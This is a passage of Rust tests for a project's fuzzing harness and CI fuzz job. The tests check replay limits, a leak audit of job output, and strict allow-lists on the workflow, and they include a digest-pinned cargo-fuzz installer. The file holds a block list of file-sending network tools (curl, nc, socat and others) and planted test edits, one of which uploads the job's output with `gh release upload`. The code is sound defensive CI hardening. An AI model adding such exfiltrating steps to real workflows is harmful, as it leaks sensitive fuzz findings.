            panic!("tmin was run {} times", given.len());
        };
        assert_eq!(args[..2], ["fuzz", "tmin"]);
        let limits: Vec<&String> = args.iter().skip_while(|a| *a != "--").collect();
        assert!(
            limits.contains(&&format!("-timeout={TIMEOUT_SECONDS}")),
            "{args:?}"
        );
        assert!(
            limits.contains(&&format!("-rss_limit_mb={RSS_LIMIT_MB}")),
            "{args:?}"
        );
        assert!(!shown.contains("crash-"), "{shown}");
        assert_eq!(*bound, Duration::from_secs(TMIN_SECONDS));
        assert!(*bound <= Duration::from_secs(120), "{bound:?}");
    }

    #[test]
    fn a_control_s_replays_carry_the_run_s_limits() {
        // RR3: both replays of a control's crash, on the control and on the target, with the
        // run's own limits after the input, bounded by at most 120 s each.
        for name in ["mldsa65_finds", "mldsa65"] {
            let replay = replay_command(Path::new("/r"), name, Path::new("/w/crash-1"));
            let args: Vec<String> = replay
                .get_args()
                .map(|a| a.to_string_lossy().into_owned())
                .collect();
            let at = args.iter().position(|a| a == "/w/crash-1").unwrap();
            assert_eq!(args[at - 1], name);
            assert_eq!(
                args[at + 1..],
                [
                    "--".to_string(),
                    format!("-timeout={TIMEOUT_SECONDS}"),
                    format!("-rss_limit_mb={RSS_LIMIT_MB}"),
                ]
            );
        }
        assert!(Duration::from_secs(REPLAY_SECONDS) <= Duration::from_secs(120));
    }

    #[test]
    fn a_replay_stopped_at_its_bound_is_a_finding_kept_and_reported() {
        // RR3: a replay of a control's crash that runs past its bound, on the control or on the
        // target, is a finding of the harness: kept as the target's, reported by its kind and
        // length, and named by no file of it. No fuzz target runs: the runner notes what it is
        // given, and the call at `stops_at` is stopped at its bound.
        let dir = target_dir().join("xtask").join("fuzz-replay-stopped");
        fresh(&dir).unwrap();
        let name = "crash-2222222222222222222222222222222222222222";
        let crash = dir.join(name);
        let bytes = b"\x00\xff a crash whose replay hangs";
        fs::write(&crash, bytes).unwrap();
        let sealing = Sealing {
            openssl: seal::OpenSsl {
                path: dir.join("no-openssl"),
                version: String::new(),
            },
            recipient: None,
            hidden: dir.join("hidden.log"),
        };
        let target = target("t290-replay-test", 16);
        let control = "mldsa65_finds";
        let work = dir.join("work");
        let smoke = work.join(CONTROL).join("artifacts");
        fs::create_dir_all(&smoke).unwrap();
        fs::write(
            smoke.join("crash-1111111111111111111111111111111111111111"),
            b"CTRL, the control's own",
        )
        .unwrap();
        let kept_by_control = work.join(control).join("artifacts");
        fs::create_dir_all(&kept_by_control).unwrap();
        fs::write(kept_by_control.join(name), bytes).unwrap();
        for (stops_at, on) in [(0, control), (1, target.name)] {
            let given = std::cell::RefCell::new(Vec::new());
            let run = |_: &mut Command, shown: &str, _: Duration| {
                let mut given = given.borrow_mut();
                given.push(shown.to_string());
                if given.len() == stops_at + 1 {
                    Ended::Stopped
                } else {
                    Ended::Failed
                }
            };
            let refused =
                control_replays(&repo_root(), target, control, &crash, &sealing, &run).unwrap_err();
            let given = given.take();
            let kept = target_dir()
                .join("fuzz")
                .join(target.name)
                .join("artifacts")
                .join(name);
            let kept_bytes = fs::read(&kept);
            let _ = fs::remove_dir_all(target_dir().join("fuzz").join(target.name));
            assert!(
                refused.contains(&format!(
                    "FINDING in {}'s harness: the replay of its control {control}'s crash on {on} \
                     ran past its bound of {REPLAY_SECONDS} s",
                    target.name
                )),
                "{refused}"
            );
            // Kept as the target's and reported, by the report that goes through the same runner
            // for `tmin`: one call after the stopped replay. The report prints each input's line
            // as it is made, and the error closes with its count.
            assert_eq!(kept_bytes.ok().as_deref(), Some(&bytes[..]), "{on}");
            assert!(refused.contains("\n  1 input(s) in all"), "{refused}");
            assert_eq!(given.len(), stops_at + 2, "{given:?}");
            assert!(
                given[stops_at].starts_with(&format!("cargo fuzz run {on} ")),
                "{given:?}"
            );
            // Named by no file of it, by the job's own leak search (S7 (a)) and plainly.
            let job = dir.join("job-output.txt");
            fs::write(&job, format!("{refused}\n")).unwrap();
            assert_eq!(audit::audit(&job, &work, &dir.join("made")), Ok(()), "{on}");
            assert!(!refused.contains("crash-"), "{refused}");
        }
    }

    #[test]
    fn a_failed_copy_of_a_finding_names_no_file_of_it() {
        // RR1, C1: a control's finding whose copy fails. What the error says is held to the same
        // leak search as the job's own output (the audit, S7 (a)), with the input kept where the
        // control kept it.
        let dir = target_dir().join("xtask").join("fuzz-failed-copy");
        fresh(&dir).unwrap();
        let name = "timeout-0d1e2f3a4b5c6d7e8f90a1b2c3d4e5f60718293a";
        let found = dir.join("found").join(name);
        fs::create_dir_all(dir.join("found")).unwrap();
        // A link to nothing: copying it fails.
        std::os::unix::fs::symlink(dir.join("nothing"), &found).unwrap();
        let target = target("t290-failed-copy-test", 16);
        let refused = kept_as_target_s(target, std::slice::from_ref(&found)).unwrap_err();
        let _ = fs::remove_dir_all(target_dir().join("fuzz").join(target.name));
        let work = dir.join("work");
        let control = work.join(CONTROL).join("artifacts");
        fs::create_dir_all(&control).unwrap();
        fs::write(
            control.join("crash-1111111111111111111111111111111111111111"),
            b"CTRL, the control's own",
        )
        .unwrap();
        let kept = work.join("mldsa65_finds").join("artifacts");
        fs::create_dir_all(&kept).unwrap();
        fs::write(kept.join(name), b"\x00\xff a finding whose copy failed").unwrap();
        let job = dir.join("job-output.txt");
        fs::write(
            &job,
            format!(
                "xtask: fuzz: the control mldsa65_finds must find its planted failure\n{refused}\n"
            ),
        )
        .unwrap();
        assert_eq!(audit::audit(&job, &work, &dir.join("made")), Ok(()));
        // And, plainly: it names the folder, and no file name or hash of libFuzzer's.
        assert!(refused.contains("a copy of a finding into"), "{refused}");
        for kind in ["crash-", "timeout-", "oom-", "leak-", "slow-unit-"] {
            assert!(!refused.contains(kind), "{kind}: {refused}");
        }
        assert!(
            !refused
                .as_bytes()
                .windows(40)
                .any(|w| w.iter().all(u8::is_ascii_hexdigit)),
            "{refused}"
        );
    }

    #[test]
    fn a_panic_that_reaches_the_job_s_output_fails_the_audit() {
        // R4: a child that panics with its input in a `Debug` form no list of forms covers, as a
        // harness's assertion does. Through the hidden log the job's output holds nothing; with
        // the redirect taken away, the audit fails on the panic's own words.
        let dir = target_dir().join("xtask").join("fuzz-panic-audit");
        fresh(&dir).unwrap();
        let work = dir.join("work");
        let artifacts = work.join(CONTROL).join("artifacts");
        fs::create_dir_all(&artifacts).unwrap();
        let name = "crash-3333333333333333333333333333333333333333";
        let input = b"CTRL\x00\x01 a planted input";
        fs::write(artifacts.join(name), input).unwrap();
        let panic = dir.join("panic.txt");
        fs::write(
            &panic,
            format!(
                "thread 'main' panicked at harness/src/lib.rs:10:5:\nassertion `left == right` \
                 failed\n  left: Header {{ magic: {:?}, rest: 2 }}\n right: Err(DeviceFault)\n",
                &input[..6]
            ),
        )
        .unwrap();
        let log = dir.join("hidden.log");
        fs::write(&log, b"").unwrap();
        let audited = |redirected: bool| {
            let mut child = Command::new("/bin/cat");
            child.arg(&panic);
            let out = if redirected {
                hidden(&mut child, &log).unwrap().output().unwrap()
            } else {
                child.output().unwrap()
            };
            let job = dir.join("job-output.txt");
            fs::write(&job, [out.stdout, out.stderr].concat()).unwrap();
            audit::audit(&job, &work, &dir.join("made"))
        };
        assert_eq!(audited(true), Ok(()));
        let refused = audited(false).unwrap_err();
        assert!(
            refused.contains("panicked at") && refused.contains("assertion `left"),
            "{refused}"
        );
        assert!(!refused.contains("CTRL"), "{refused}");
    }

    /// The fuzz job of `ci`, up to the next job: the next line indented exactly two spaces whose
    /// first character starts a key. A comment line, a blank line or a line of only spaces does
    /// not end it (RR2).
    fn fuzz_job(ci: &str) -> &str {
        let job = ci
            .split("\n  fuzz:\n")
            .nth(1)
            .expect("ci.yml has a job `fuzz`");
        let end = job
            .match_indices("\n  ")
            .find(|(i, _)| {
                job[i + 3..].starts_with(|c: char| c.is_ascii_alphanumeric() || c == '_')
            })
            .map_or(job.len(), |(i, _)| i);
        &job[..end]
    }

    /// The fuzz job's own keys, exactly as it holds them today (RR2): `defaults`, `container`,
    /// `services` and any other key are refused.
    const FUZZ_JOB_KEYS: [&str; 8] = [
        "name",
        "needs",
        "if",
        "runs-on",
        "timeout-minutes",
        "strategy",
        "env",
        "steps",
    ];

    /// The fuzz job's environment, exactly (RR2).
    const FUZZ_JOB_ENV: [&str; 1] = ["      TARGET: ${{ matrix.target }}"];

    /// The keys a step of the fuzz job may hold (RR2): no `working-directory`, no `env`.
    const FUZZ_STEP_KEYS: [&str; 7] = [
        "name",
        "if",
        "continue-on-error",
        "uses",
        "with",
        "run",
        "shell",
    ];

    /// The key a line of YAML starts, after its indent and a list's `- `.
    fn key_of(line: &str) -> &str {
        let line = line.trim_start();
        let line = line.strip_prefix("- ").unwrap_or(line);
        line.split(':').next().unwrap_or(line).trim()
    }

    /// The number of spaces before `line`'s text.
    fn indent_of(line: &str) -> usize {
        line.len() - line.trim_start().len()
    }

    /// The actions the fuzz job may use, pinned, and no others (R3).
    const FUZZ_JOB_USES: [&str; 2] = [
        "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
    ];

    /// The fuzz job's commands, in order, and no others (R3).
    const FUZZ_JOB_RUNS: [&str; 5] = [
        "bash .github/ci/install-rust.sh",
        "bash .github/ci/install-cargo-fuzz.sh",
        "set -o pipefail\ncargo --locked xtask fuzz \"$TARGET\" --seconds 180 2>&1 | tee \
         \"$RUNNER_TEMP/fuzz-job-output.txt\"",
        "cargo --locked xtask fuzz audit \"$RUNNER_TEMP/fuzz-job-output.txt\"",
        "bash .github/ci/checkout-unchanged.sh",
    ];

    /// The fuzz job's one upload, exactly: the sealed folder alone, on a job that failed or was
    /// cancelled (R2, R3).
    const FUZZ_JOB_UPLOAD: &str = "      - name: Keep the sealed findings
        if: failure() || cancelled()
        continue-on-error: true
        uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
        with:
          name: fuzz-findings-${{ matrix.target }}
          path: target/fuzz/${{ matrix.target }}/sealed
          if-no-files-found: ignore
          retention-days: 14
          overwrite: true
";

    /// Programs that send files elsewhere, none of which the fuzz job may name (R3).
    const SENDERS: [&str; 19] = [
        "gh", "curl", "wget", "scp", "sftp", "ftp", "rsync", "ssh", "nc", "ncat", "netcat",
        "socat", "telnet", "aws", "gsutil", "gcloud", "az", "azcopy", "rclone",
    ];

    /// `text`'s lines without its comments and blank lines.
    fn lines_run(text: &str) -> Vec<&str> {
        text.lines()
            .filter(|l| !l.trim_start().starts_with('#') && !l.trim().is_empty())
            .collect()
    }

    /// The steps of a job, each from its `- ` line to the next, comments taken out.
    fn steps(job: &str) -> Vec<String> {
        let mut steps: Vec<String> = Vec::new();
        let mut in_steps = false;
        for line in lines_run(job) {
            if line == "    steps:" {
                in_steps = true;
            } else if in_steps {
                if line.starts_with("      - ") {
                    steps.push(String::new());
                }
                if let Some(step) = steps.last_mut() {
                    step.push_str(line);
                    step.push('\n');
                }
            }
        }
        steps
    }

    /// The value of `key` on one of `step`'s lines, its own or after the step's `- `.
    fn value<'a>(line: &'a str, key: &str) -> Option<&'a str> {
        let line = line.trim_start();
        let line = line.strip_prefix("- ").unwrap_or(line);
        line.strip_prefix(key)?.strip_prefix(':').map(str::trim)
    }

    /// The command a step runs, a block's lines joined, if it runs one.
    fn command(step: &str) -> Option<String> {
        let lines: Vec<&str> = step.lines().collect();
        let at = lines.iter().position(|l| value(l, "run").is_some())?;
        let first = value(lines[at], "run")?;
        if first != "|" {
            return Some(first.to_string());
        }
        let indent = |l: &str| l.len() - l.trim_start().len();
        let key = indent(lines[at]);
        Some(
            lines[at + 1..]
                .iter()
                .take_while(|l| indent(l) > key)
                .map(|l| l.trim())
                .collect::<Vec<_>>()
                .join("\n"),
        )
    }

    /// What in `ci`'s fuzz job would let an input out in the clear, as an allow-list (FZ3 (c),
    /// FS4, FS5 (c), R3): the pinned actions alone, the one upload exactly, the job's commands
    /// alone and in order, only `bash` as a shell, no program that sends files, and no cache.
    fn fuzz_job_problems(ci: &str) -> Vec<String> {
        let job = fuzz_job(ci);
        let steps = steps(job);
        let mut problems = Vec::new();
        let mut uses: Vec<&str> = lines_run(job)
            .into_iter()
            .filter_map(|l| value(l, "uses"))
            .map(|u| u.split(" #").next().unwrap_or(u).trim())
            .collect();
        uses.sort_unstable();
        if uses != FUZZ_JOB_USES {
            problems.push(format!(
                "the job uses {uses:?}, not exactly {FUZZ_JOB_USES:?}"
            ));
        }
        let uploads: Vec<&str> = steps
            .iter()
            .filter(|s| s.contains("upload-artifact"))
            .map(String::as_str)
            .collect();
        if uploads != [FUZZ_JOB_UPLOAD] {
            problems.push(format!(
                "its uploads are {uploads:?}, not the sealed folder's alone"
            ));
        }
        let runs: Vec<String> = steps.iter().filter_map(|s| command(s)).collect();
        if runs != FUZZ_JOB_RUNS {
            problems.push(format!("its commands are {runs:?}, not {FUZZ_JOB_RUNS:?}"));
        }
        for line in lines_run(job) {
            if value(line, "shell").is_some_and(|s| s != "bash") {
                problems.push(format!("a shell that is not bash: `{}`", line.trim()));
            }
            let words = line.split(|c: char| !(c.is_ascii_alphanumeric() || "-_.".contains(c)));
            for word in words.filter(|w| SENDERS.contains(w)) {
                problems.push(format!("`{word}`, which sends files, in `{}`", line.trim()));
            }
        }
        // The fuzz step itself keeps `bash`: another shell, or none, can change what a child prints
        // or where its files go (the CSA's ruling §12).
        let fuzz_step = steps.iter().find(|s| s.contains("xtask fuzz \"$TARGET\""));
        if !fuzz_step.is_some_and(|s| s.lines().any(|l| l.trim() == "shell: bash")) {
            problems.push("the fuzz step does not run under `shell: bash`".to_string());
        }
        // The job's own keys and environment, and each step's keys, as allow-lists (RR2).
        let lines = lines_run(job);
        let keys: Vec<&str> = lines
            .iter()
            .filter(|l| indent_of(l) == 4)
            .map(|l| key_of(l))
            .collect();
        if keys != FUZZ_JOB_KEYS {
            problems.push(format!(
                "the job's keys are {keys:?}, not {FUZZ_JOB_KEYS:?}"
            ));
        }
        let env: Vec<&str> = lines
            .iter()
            .skip_while(|l| **l != "    env:")
            .skip(1)
            .take_while(|l| indent_of(l) > 4)
            .copied()
            .collect();
        if env != FUZZ_JOB_ENV {
            problems.push(format!("its environment is {env:?}, not {FUZZ_JOB_ENV:?}"));
        }
        for step in &steps {
            for line in step.lines() {
                let own = indent_of(line) == 8
                    || (indent_of(line) == 6 && line.trim_start().starts_with("- "));
                if own && !FUZZ_STEP_KEYS.contains(&key_of(line)) {
                    problems.push(format!("a step's key `{}`", key_of(line)));
                }
            }
        }
        let text = lines.join("\n");
        for refused in [
            "actions/cache",
            "cache:",
            "/artifacts",
            "/corpus",
            "fuzz-hidden",
            "container:",
            "services:",
        ] {
            if text.contains(refused) {
                problems.push(format!("`{refused}` in the job"));
            }
        }
        if !job.contains(
            "if: always()\n        run: cargo --locked xtask fuzz audit \
             \"$RUNNER_TEMP/fuzz-job-output.txt\"\n",
        ) {
            problems.push("the audit does not run whatever the fuzz step did".to_string());
        }
        problems
    }

    /// The jobs that may hold permissions of their own, to look up the last passing run (the
    /// CSA's ruling on FR3 (a), RR7), and exactly the scopes they hold.
    const JOB_PERMISSIONS: [&str; 3] = ["changes", "processors", "merge-rule"];
    const JOB_SCOPES: [&str; 2] = ["contents: read", "actions: read"];

    /// The workflow's top-level keys and its environment, exactly as they are: a `defaults:` or
    /// another variable there reaches the fuzz job (the CSA's ruling §12).
    const WORKFLOW_KEYS: [&str; 6] = ["name", "on", "permissions", "concurrency", "env", "jobs"];
    const WORKFLOW_ENV: [&str; 1] = ["  INTUENCE_BOOT_TEST_TIMEOUT: 600"];

    /// What in `ci`'s frame would let a run reach more than it should (FR3): its triggers other
    /// than a pull request and a push to `main`, permissions beyond reading, a checkout that
    /// keeps its credentials, and top-level keys or variables beyond today's.
    fn frame_problems(ci: &str) -> Vec<String> {
        let lines = lines_run(ci);
        let mut problems = Vec::new();
        let block = |key: &str| -> Vec<&str> {
            lines
                .iter()
                .skip_while(|l| **l != key)
                .skip(1)
                .take_while(|l| l.starts_with(' '))
                .copied()
                .collect()
        };
        if block("on:") != ["  pull_request:", "  push:", "    branches: [main]"] {
            problems.push(format!("its triggers are {:?}", block("on:")));
        }
        if block("permissions:") != ["  contents: read"] {
            problems.push(format!("its permissions are {:?}", block("permissions:")));
        }
        let top: Vec<&str> = lines
            .iter()
            .filter(|l| !l.starts_with(' '))
            .map(|l| key_of(l))
            .collect();
        if top != WORKFLOW_KEYS {
            problems.push(format!(
                "its top-level keys are {top:?}, not {WORKFLOW_KEYS:?}"
            ));
        }
        if block("env:") != WORKFLOW_ENV {
            problems.push(format!(
                "its environment is {:?}, not {WORKFLOW_ENV:?}",
                block("env:")
            ));
        }
        let text = lines.join("\n");
        for refused in [
            "pull_request_target",
            "workflow_run",
            "write-all",
            "read-all",
        ] {
            if text.contains(refused) {
                problems.push(format!("`{refused}` in the workflow"));
            }
        }
        let indent = |l: &str| l.len() - l.trim_start().len();
        let (mut in_jobs, mut job) = (false, "");
        for (at, line) in lines.iter().enumerate() {
            if *line == "jobs:" {
                in_jobs = true;
            } else if in_jobs && indent(line) == 2 {
                job = line.trim().strip_suffix(':').unwrap_or(job);
            }
            // The workflow's own is held above. In a job, only the three that look up the last
            // passing run hold any, and exactly the workflow's own and `actions: read` (the CSA's
            // ruling on FR3 (a), RR7). The fuzz job holds none.
            if let Some(inline) = value(line, "permissions") {
                let scopes: Vec<&str> = lines[at + 1..]
                    .iter()
                    .take_while(|l| indent(l) > indent(line))
                    .map(|l| l.trim())
                    .collect();
                let allowed = indent(line) == 0
                    || (indent(line) == 4
                        && JOB_PERMISSIONS.contains(&job)
                        && inline.is_empty()
                        && scopes == JOB_SCOPES);
                if !allowed {
                    problems.push(format!(
                        "permissions in the job `{job}`: `{}` {scopes:?}",
                        line.trim()
                    ));
                }
            }
            if value(line, "uses").is_some_and(|u| u.starts_with("actions/checkout@")) {
                // The column of the step's `- `: the uses line's own, or two before its key's.
                let dash = if line.trim_start().starts_with("- ") {
                    indent(line)
                } else {
                    indent(line).saturating_sub(2)
                };
                let kept = lines[at + 1..]
                    .iter()
                    .take_while(|l| indent(l) > dash)
                    .any(|l| l.trim() == "persist-credentials: false");
                if !kept {
                    problems.push(format!("a checkout that keeps its credentials, line {at}"));
                }
            }
        }
        problems
    }

    /// What outside `ci.yml`'s fuzz job, in the workflow `name` with text `text`, runs a fuzzer
    /// or reaches what one leaves (FZ4).
    fn fuzzing_elsewhere(name: &str, text: &str) -> Vec<String> {
        let rest = if name == "ci.yml" {
            text.replace(fuzz_job(text), "")
        } else {
            text.to_string()
        };
        // What runs, not what the comments say about the fuzz job.
        let rest = lines_run(&rest).join("\n");
        [
            "xtask fuzz",
            "cargo fuzz",
            "cargo-fuzz",
            "target/fuzz",
            "fuzz-hidden",
        ]
        .iter()
        .filter(|word| rest.contains(*word))
        .map(|word| format!("{name}: `{word}` outside ci.yml's fuzz job"))
        .collect()
    }

    #[test]
    fn only_ci_s_fuzz_job_fuzzes() {
        let dir = repo_root().join(".github/workflows");
        let mut seen = Vec::new();
        let mut names = Vec::new();
        for entry in fs::read_dir(&dir).unwrap() {
            let path = entry.unwrap().path();
            let name = path.file_name().unwrap().to_string_lossy().into_owned();
            let text = fs::read_to_string(&path).unwrap();
            seen.extend(fuzzing_elsewhere(&name, &text));
            names.push(name);
        }
        assert!(names.iter().any(|n| n == "ci.yml"), "{names:?}");
        assert_eq!(seen, Vec::<String>::new());
        // Planted: a fuzzer run in another workflow, and an upload of the work folder elsewhere.
        assert!(!fuzzing_elsewhere("other.yml", "      - run: cargo xtask fuzz aml\n").is_empty());
        let ci = fs::read_to_string(dir.join("ci.yml")).unwrap();
        let elsewhere = ci.replace(
            "path: target/xtask/deny",
            "path: |\n            target/xtask/deny\n            target/fuzz",
        );
        assert_ne!(elsewhere, ci);
        assert!(!fuzzing_elsewhere("ci.yml", &elsewhere).is_empty());
    }

    #[test]
    fn ci_uploads_only_sealed_inputs_caches_nothing_and_audits_its_log() {
        let ci = fs::read_to_string(repo_root().join(".github/workflows/ci.yml")).unwrap();
        assert_eq!(fuzz_job_problems(&ci), Vec::<String>::new());
        let sealed = "path: target/fuzz/${{ matrix.target }}/sealed";
        let upload = "      - name: Keep the sealed findings\n";
        let before_upload = |step: &str| ci.replace(upload, &format!("{step}{upload}"));
        // In the fuzz job: `with` in place of the first `at` after the job's start.
        let start = ci.find("\n  fuzz:\n").unwrap();
        let in_job = |at: &str, with: &str| {
            let i = start + ci[start..].find(at).unwrap();
            format!("{}{with}{}", &ci[..i], &ci[i + at.len()..])
        };
        let last = "        run: bash .github/ci/checkout-unchanged.sh\n";
        let after_last = |lines: &str| in_job(last, &format!("{last}{lines}"));
        let second_upload = "      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9\n        \
                             with:\n          path: target\n";
        let planted = [
            // An upload in the clear, and a quoted upload of the whole work folder (R3).
            ci.replace(sealed, "path: target/fuzz/${{ matrix.target }}/artifacts"),
            ci.replace(sealed, "path: \"target/fuzz/${{ matrix.target }}\""),
            // A second upload, and a cache: under its own name, and under another (R3).
            before_upload(
                "      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9\n        \
                 with:\n          path: target/fuzz\n",
            ),
            before_upload(
                "      - uses: actions/cache@v4\n        with:\n          path: target\n          \
                 key: fuzz\n",
            ),
            before_upload(
                "      - uses: someone/keep-files@0123456789abcdef0123456789abcdef01234567\n        \
                 with:\n          keep: target\n",
            ),
            // A command that sends a file elsewhere, and another shell (R3).
            before_upload(
                "      - run: gh release upload v0 \"$RUNNER_TEMP/fuzz-job-output.txt\"\n",
            ),
            before_upload("      - shell: python\n        run: print(1)\n"),
            // No audit, the audit only on success, no pipefail, and the upload only on failure.
            ci.replace("xtask fuzz audit", "xtask fuzz list"),
            ci.replace(
                "if: always()\n        run: cargo --locked xtask fuzz audit",
                "run: cargo --locked xtask fuzz audit",
            ),
            ci.replace("          set -o pipefail\n", ""),
            ci.replace("if: failure() || cancelled()", "if: failure()"),
            // C2, RR2: a second upload after the last step, behind an indented comment or a line
            // of only spaces, where the job used to end.
            after_last(&format!("  # a note\n{second_upload}")),
            after_last(&format!("    \n{second_upload}")),
            // RR2: the job's own `defaults` with a working folder, and without one; a step's
            // working folder; and another variable in the job's environment.
            in_job(
                "    steps:\n",
                "    defaults:\n      run:\n        working-directory: target/fuzz\n    steps:\n",
            ),
            in_job(
                "    steps:\n",
                "    defaults:\n      run:\n        shell: bash\n    steps:\n",
            ),
            in_job(
                "      - name: Install cargo-fuzz 0.13.2\n",
                "      - name: Install cargo-fuzz 0.13.2\n        working-directory: target\n",
            ),
            in_job(
                "      TARGET: ${{ matrix.target }}\n",
                "      TARGET: ${{ matrix.target }}\n      CARGO_TARGET_DIR: elsewhere\n",
            ),
            // The CSA's §12: the fuzz step without `shell: bash`, under another shell, and with an
            // environment of its own.
            in_job("        shell: bash\n", ""),
            in_job("        shell: bash\n", "        shell: sh\n"),
            in_job(
                "        shell: bash\n",
                "        shell: bash\n        env:\n          RUSTFLAGS: -Cdebuginfo=2\n",
            ),
        ];
        for (n, planted) in planted.iter().enumerate() {
            assert_ne!(planted, &ci, "plant {n} did not change the file");
            assert!(
                !fuzz_job_problems(planted).is_empty(),
                "plant {n} was not seen"
            );
        }
    }

    /// CI's installer of cargo-fuzz (TASKS item 315).
    const INSTALLER: &str = ".github/ci/install-cargo-fuzz.sh";
    /// The SHA-256 of cargo-fuzz 0.13.2's crate, which the installer checks before it unpacks
    /// anything. Three records agree (TASKS item 315): the crate Cargo fetched for TASKS item 144
    /// on 2026-11-26, hashed; the checksum crates.io's index gives that version, as Cargo keeps
    /// it; and crates.io's own record of the version, read on 2026-12-11.
    const DIGEST: &str = "5acfd01930e49823e58c30dd8012d3338a620377d7c7d4cc140ca4b2169400e2";
    /// Where the digest is recorded.
    const PROVENANCE: &str = "docs/engineering/SOURCE_PROVENANCE.md";
    /// The installer's lines that must stand as they are: nothing of the crate is unpacked before
    /// its digest is checked, and nothing but its own lock is built.
    const INSTALLER_LINES: [(&str, &str); 3] = [
        (
            "\nset -euo pipefail\n",
            "the line that stops it at the first failure",
        ),
        (
            "\ncurl -sSf --proto '=https' --tlsv1.2 --retry 3 -o \"$crate\" \\\n  \"https://static.crates.io/crates/cargo-fuzz/cargo-fuzz-$version.crate\"\necho \"$digest  $crate\" | sha256sum --check --strict\ntar -xzf \"$crate\" -C \"$work\"\n",
            "the download, the check of its digest, and then the unpacking",
        ),
        (
            "\ncargo install --locked --path \"$source\"\n",
            "the build from the crate's own lock",
        ),
    ];

    /// The installer as reviewed, whole (role 16's condition IF1 on TASKS item 315). The committed
    /// file must be this text and nothing else, so a line added anywhere in it is refused: a second
    /// sender, or a process left running past the install step, which could see a finding before
    /// it is sealed (SF-18). Change the file and this copy together.
    const INSTALLER_TEXT: &str = r#"#!/usr/bin/env bash
# Installs cargo-fuzz for `cargo xtask fuzz` in ci.yml's fuzz job (TASKS items 144 and 315;
# CLAUDE.md §60). It runs in CI alone: the development Mac installs the same release with
# `cargo install --locked`, and has no `sha256sum`.
#
# The crate is crates.io's, checked against the SHA-256 below before anything in it is read or
# built. It carries its own Cargo.lock, and `--locked` holds each of its dependencies to the
# checksum that lock names, so the whole tool rests on this one digest. cargo-fuzz runs before
# a finding is sealed and sees its input in the clear (SF-18), so it is pinned as cargo-deny is.
# The tests in developer-tools/xtask/src/fuzz.rs hold this file whole, line for line, against
# their own copy of it (role 16's condition IF1): change the two together.
set -euo pipefail

version=0.13.2
digest=5acfd01930e49823e58c30dd8012d3338a620377d7c7d4cc140ca4b2169400e2
registry='registry+https://github.com/rust-lang/crates.io-index'

work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
crate="$work/cargo-fuzz-$version.crate"
curl -sSf --proto '=https' --tlsv1.2 --retry 3 -o "$crate" \
  "https://static.crates.io/crates/cargo-fuzz/cargo-fuzz-$version.crate"
echo "$digest  $crate" | sha256sum --check --strict
tar -xzf "$crate" -C "$work"
source="$work/cargo-fuzz-$version"

# Every package of its lock but itself comes from crates.io, with a checksum.
lock="$source/Cargo.lock"
packages=$(grep -c '^\[\[package\]\]$' "$lock")
from_crates_io=$(grep -cxF "source = \"$registry\"" "$lock")
checksums=$(grep -cE '^checksum = "[0-9a-f]{64}"$' "$lock")
sources=$(grep -c '^source = ' "$lock")
if [[ $((packages - 1)) -ne $from_crates_io || $sources -ne $from_crates_io || $checksums -ne $from_crates_io ]]; then
  echo "::error::cargo-fuzz $version's lock holds $packages packages: $sources with a source, $from_crates_io from crates.io, $checksums with a checksum" >&2
  exit 1
fi
echo "cargo-fuzz $version's lock: $from_crates_io dependencies, each from crates.io with a checksum"

cargo install --locked --path "$source"
installed=$(cargo fuzz --version)
if [[ $installed != "cargo-fuzz $version" ]]; then
  echo "::error::the installed tool is not cargo-fuzz $version: $installed" >&2
  exit 1
fi
"#;

    /// What keeps `installer` from being [`INSTALLER_TEXT`]: nothing, if it is that text. The
    /// lines the two share at the start and at the end are set aside, and what is left is one
    /// problem, which names the lines it holds and the copy's lines in their place.
    fn installer_whole_problems(installer: &str) -> Vec<String> {
        if installer == INSTALLER_TEXT {
            return Vec::new();
        }
        let held: Vec<&str> = installer.lines().collect();
        let copy: Vec<&str> = INSTALLER_TEXT.lines().collect();
        let head = held.iter().zip(&copy).take_while(|(a, b)| a == b).count();
        let tail = held[head..]
            .iter()
            .rev()
            .zip(copy[head..].iter().rev())
            .take_while(|(a, b)| a == b)
            .count();
        let (added, removed) = (
            &held[head..held.len() - tail],
            &copy[head..copy.len() - tail],
        );
        if added.is_empty() && removed.is_empty() {
            return vec![format!(
                "{INSTALLER} differs from fuzz.rs's copy of it in its line endings alone"
            )];
        }
        let named = |lines: &[&str]| -> String {
            if lines.is_empty() {
                return "nothing".to_string();
            }
            let quoted: Vec<String> = lines.iter().map(|line| format!("`{line}`")).collect();
            quoted.join(", ")
        };
        vec![format!(
            "{INSTALLER} is not fuzz.rs's copy of it: at its line {}, it holds {} where the copy holds {}",
            head + 1,
            named(added),
            named(removed)
        )]
    }

    /// What is wrong with `installer` and `provenance` against this module's release and
    /// [`DIGEST`]: nothing, if they agree.
    fn installer_problems(installer: &str, provenance: &str) -> Vec<String> {
        let version = CARGO_FUZZ.strip_prefix("cargo-fuzz ").unwrap_or(CARGO_FUZZ);
        let mut problems = Vec::new();
        for (what, line) in [
            ("version", format!("\nversion={version}\n")),
            ("digest", format!("\ndigest={DIGEST}\n")),
        ] {
            if installer.matches(&line).count() != 1 {
                problems.push(format!(
                    "{INSTALLER} does not install fuzz.rs's {what}, `{}`",
                    line.trim()
                ));
            }
        }
        for needed in [CARGO_FUZZ, DIGEST] {
            if !provenance.contains(needed) {
                problems.push(format!("{PROVENANCE} does not record `{needed}`"));
            }
        }
        for (lines, what) in INSTALLER_LINES {
            if installer.matches(lines).count() != 1 {
                problems.push(format!("{INSTALLER} no longer holds, once, {what}"));
            }
        }
        problems
    }

    /// `plant`, made in the committed installer and provenance file, must be named by one
    /// problem, holding `expected`.
    fn installer_named(plant: impl Fn(&mut String, &mut String), expected: &str) {
        let root = repo_root();
        let mut installer = fs::read_to_string(root.join(INSTALLER)).unwrap();
        let mut provenance = fs::read_to_string(root.join(PROVENANCE)).unwrap();
        let was = (installer.clone(), provenance.clone());
        plant(&mut installer, &mut provenance);
        assert_ne!(
            (&installer, &provenance),
            (&was.0, &was.1),
            "nothing was planted for {expected:?}"
        );
        let problems = installer_problems(&installer, &provenance);
        assert!(
            problems.len() == 1 && problems[0].contains(expected),
            "{expected:?}: {problems:?}"
        );
    }

    /// TASKS item 315 (finding C287-C4; SF-30): CI installs cargo-fuzz by its crate's SHA-256, as
